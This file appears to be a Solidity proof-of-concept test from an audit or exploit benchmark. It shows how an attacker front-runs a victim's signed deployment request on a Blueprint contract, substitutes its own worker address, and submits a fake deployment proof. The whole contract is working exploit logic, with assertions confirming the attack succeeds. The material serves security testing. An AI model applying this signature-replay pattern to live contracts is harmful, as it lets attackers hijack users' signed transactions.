// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L02_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim;
    address internal attacker;
    address internal attackerWorker;
    address internal intendedWorker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);
        attackerWorker = address(0xCAFE);
        intendedWorker = address(0xDEAD);

        _victim(victim);
        _attacker(attacker);
        _attacker(attackerWorker);
        _protocol(address(blueprint));

        _setupNFT();

        bytes32 targetProjectId = keccak256("target-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(targetProjectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithSigWithNFT(
            targetProjectId, proposal, attackerWorker, serverURL, sig, 1
        );

        (BlueprintCore.Status status, address deployWorkerAddr) =
            blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status not pickup");
        assertEq(deployWorkerAddr, attackerWorker, "attacker worker not assigned");

        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(targetProjectId, requestID, "maliciousProof");
        assertEq(blueprint.getDeploymentProof(requestID), "maliciousProof");

        vm.prank(victim);
        vm.expectRevert();
        blueprint.createAgentWithSigWithNFT(
            targetProjectId, proposal, intendedWorker, serverURL, sig, 1
        );
    }

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
    }
}
